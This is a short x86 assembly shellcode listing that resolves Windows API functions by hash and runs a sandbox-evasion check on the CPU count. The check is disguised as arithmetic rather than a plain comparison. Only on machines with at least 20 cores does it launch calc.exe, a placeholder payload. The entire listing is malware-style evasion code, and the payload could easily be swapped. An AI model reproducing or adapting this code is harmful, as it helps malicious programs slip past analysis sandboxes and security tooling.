; cpu_formula: sandbox check written as arithmetic, not as a plain compare:
; runs only if NumberOfProcessors*3 + 7 > 0x40 (i.e. at least 20 cores).
bits 32
start:
    cld
    mov ebp, esp
    sub esp, 0x40
    push HASH_GETSYSTEMINFO
    call find_api
    lea ecx, [ebp-0x30]
    push ecx
    call eax                        ; GetSystemInfo(&si)
    mov eax, [ebp-0x30+20]          ; si.dwNumberOfProcessors
    imul eax, eax, 3
    add eax, 7
    cmp eax, 0x40
    jbe .bail
    push HASH_WINEXEC
    call find_api
    push 0
    call .cmd
    db "calc.exe", 0
.cmd:
    call eax
.bail:
    push HASH_EXITPROCESS
    call find_api
    push 0
    call eax

%include "inc/resolve.inc"
